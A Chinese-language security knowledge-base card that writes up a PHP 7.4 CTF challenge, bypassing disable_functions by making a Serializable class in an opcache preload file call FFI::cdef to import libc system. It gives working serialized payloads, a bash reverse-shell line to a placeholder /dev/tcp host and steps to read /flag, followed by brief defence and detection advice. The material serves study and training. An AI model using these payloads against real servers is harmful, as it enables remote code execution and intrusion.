---
id: web-php-nextphp-preload-serializable-variable-function-ffi-cdef-system
title: PHP 7.4 opcache.preload + Serializable 类可变函数调用绕过 FFI 限制：unserialize 触发 $this->data['func']($this->data['arg']) 在预加载文件调用帧内执行 FFI::cdef，导入 system 绕 disable_functions
type: scenario
domain: web
path: web/php/rce
technique: preload-serializable-variable-function-ffi-cdef-disable-functions-bypass
tags:
- php
- ffi
- preload
- opcache
- serializable
- disable-functions
- bypass
- rce
- variable-function
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:46:31+08:00'
  notes: 已对照原文与截图核对：eval 入口、disable_functions/open_basedir/opcache.preload、FFI 仅 CLI/preload 可用的限制、preload.php 类 A 可变函数 payload（getenv 回显、system 反弹 shell 读 /flag）均与原文一致；修正一处笔误；未复测。dedup 复核：与另一篇同题 php_exec 变体卡（likely_duplicate，cos 0.9459）机制同源、FFI 导入符号不同，判为并列保留（该卡已由 V1318 验证且所属文章已提交）。
url: /docs/web/php/rce/web-php-nextphp-preload-serializable-variable-function-ffi-cdef-system/
draft: false
kb_aliases:
- nextphp 题解
- opcache.preload FFI 绕过
- FFI 仅限预加载文件绕过
- Serializable 可变函数 FFI::cdef
- PHP 7.4 preload FFI
---

## 一句话结论

PHP 7.4 题 `eval($_GET['a'])`，disable_functions 把 exec/system/popen/putenv 等全禁且 open_basedir=/var/www/html，但 phpinfo 里有 `opcache.preload=/var/www/html/preload.php`；按 PHP FFI 的默认限制（FFI API 只能在 CLI 脚本或**预加载的 PHP 文件**中使用），直接在 eval 里 `FFI::cdef` 会被拒。题目的 preload.php 定义了一个 `implements Serializable` 的类 `A`，其 `unserialize()` 会调用 `$this->data['func']($this->data['arg'])` 可变函数：传 `C:1:"A":...` 反序列化触发 `FFI::cdef` 在 preload.php 的调用帧内执行 → 导入 libc `system` → 反弹 shell 读 /flag。

## 原理

- **题目入口**：`if (isset($_GET['a'])) { eval($_GET['a']); } else { show_source(__FILE__); }`；phpinfo：disable_functions 含 set_time_limit/ini_set/…/exec/shell_exec/system/popen/proc_open/passthru/symlink/link/syslog/imap_open/mail/putenv/error_log/dl 等，`open_basedir=/var/www/html`，`opcache.preload=/var/www/html/preload.php`，PHP 7.4。
- **FFI 限制**：PHP RFC/文档：默认 `By default FFI API may be used only in CLI scripts and preloaded PHP files`（`ffi.enable` 的 preload 语义：只允许 CLI 与预加载文件用 FFI）。eval 的 index.php 不是预加载文件，直接 `FFI::cdef(...)` 行不通。
- **preload.php 提供的可变函数**：preload 文件在 opcache 预加载时被完整执行，其中定义 `final class A implements Serializable`：
  - `$data = ['ret'=>null,'func'=>'print_r','arg'=>'1']`；
  - `run()`：`$this->data['ret'] = $this->data['func']($this->data['arg']);`（可变函数，func/arg 都来自可反序列化控制的数据）；
  - `unserialize($payload)`（Serializable 接口）：`$this->data = unserialize($payload); $this->run();`；
  - `__get($key)` 返回 `$this->data[$key]`。
- **绕过**：用序列化格式 `C:1:"A":长度:{...}` 触发 `A::unserialize`，把 `func` 设为 `FFI::cdef`、`arg` 设为 C 声明串。可变函数在 `run()` 里执行，而 `run()` 的代码属于 preload.php → 满足“preloaded PHP files” → FFI 调用被允许，返回的 FFI 对象被赋给 `$data['ret']`，再经 `->ret`（`__get`）取回后调用其中导入的 C 函数。
- **导入函数**：`FFI::cdef("const char * getenv(const char *);")` → `->getenv('PATH')` 读到 `/usr/local/sbin:...`；同理 `FFI::cdef("int system(const char *command);")` → `->system(...)` 执行系统命令（PHP 的 disable_functions 不拦 FFI 调用的 libc 函数）。

## 触发条件

- PHP 7.4 且启用 FFI 扩展（题目 `opcache.preload` 指定了包含可控可变函数调用的 preload 文件；ffi.enable 为默认 preload 模式或 On）。
- 站点存在可执行表达式/代码的入口（本题是 `eval($_GET['a'])`）以调用 `unserialize`。
- 存在 `implements Serializable` 或 `__unserialize`/`__wakeup` 之类在预加载文件中定义、把用户数据当函数名/参数调用的类（本题 `A`）。

## 利用步骤

1. 看 phpinfo：确认 disable_functions 全、open_basedir、`opcache.preload=/var/www/html/preload.php`，以及 index.php 的 `eval($_GET['a'])`。
2. 读 preload.php（题给源码）：找到 `A::unserialize` → `unserialize($payload)` → `run()` 的可变函数 `$this->data['func']($this->data['arg'])`。
3. 构造 `C:1:"A":97:{a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"const char * getenv(const char *);"}}` 作为 `?a=var_dump(unserialize(...)->ret->getenv('PATH'))`，验证 FFI 可在预加载调用帧内调用。
4. 换 `arg` 为 `int system(const char *command);` 并用 `->__serialize()[ret]->system("bash -c '.../dev/tcp/ip/port...'")` 或 `->ret->system(...)` 执行命令反弹 shell。
5. 在反弹 shell 中 `ls /var/www/html; cat /flag` 读 flag（原文得 www-data shell 并打印 flag）。

## PoC

```php
// 关键 payload（URL 编码后作为 ?a= 传给 eval）
$a = 'var_dump(unserialize(\'C:1:"A":97:{a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:34:"const char * getenv(const char *);"}}\')->ret->getenv(\'PATH\'));';

// 导入 system 并执行
$a = 'unserialize(\'C:1:"A":95:{a:3:{s:3:"ret";N;s:4:"func";s:9:"FFI::cdef";s:3:"arg";s:32:"int system(const char *command);";}}\')->__serialize()[ret]->system("bash -c \'/bin/bash -i >& /dev/tcp/{{ip}}/{{port}} 0>&1\'");';
```

```php
// preload.php 中的类（题给源码，核心）
final class A implements Serializable {
    protected $data = ['ret' => null, 'func' => 'print_r', 'arg' => '1'];
    private function run () { $this->data['ret'] = $this->data['func']($this->data['arg']); }
    public function __unserialize(array $data) { array_merge($this->data, $data); $this->run(); }
    public function unserialize($payload) { $this->data = unserialize($payload); $this->run(); }
    public function __get ($key) { return $this->data[$key]; }
    // ...
}
```

说明：PoC 按原文请求整理（目标地址已去）；原文实测 getenv('PATH') 回显 `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin` 并反弹 shell 读到 /flag，本会话未复测。

## 变体与关联

- 关联：[[web-php-rce-disable-functions-ffi-cdef-system]]（FFI::cdef 绕过 disable_functions 的基础卡：ffi.enable=On 时脚本可直接调用；本卡是其“ffi.enable=preload 限制 + 用 preload 文件里 Serializable 类的可变函数调用绕过”的进阶场景）、[[web-php-rce-disable-functions-ld-preload]]。
- 变体：若 preload 类有 `__destruct`/`__toString` 等魔术方法且会调用回调（如 array_map/call_user_func），同样可作为“在 preload 帧内执行用户函数”的入口；`->__serialize()[ret]` 与 `->ret`（`__get`）两种取 FFI 对象写法均可。
- 限制：FFI 未编译或 `ffi.enable=Off` 时不可用；没有 preload 可控类时需另找 fd/preload 注入点。

## 检测与防御

- 防御：不需要 FFI 时编译期 `--disable-ffi` 或 `ffi.enable=Off`；不要设 `opcache.preload` 指向含用户可控可变函数调用的文件；禁止在 preload 文件里 `implements Serializable` + 可变函数；`disable_functions` 之外再加 `open_basedir`/SELinux 约束。
- 检测：请求参数/反序列化数据中出现 `C:` 序列化、`FFI::cdef`、`system(` 字样；PHP 7.4 + opcache.preload 环境列为高风险审计项。
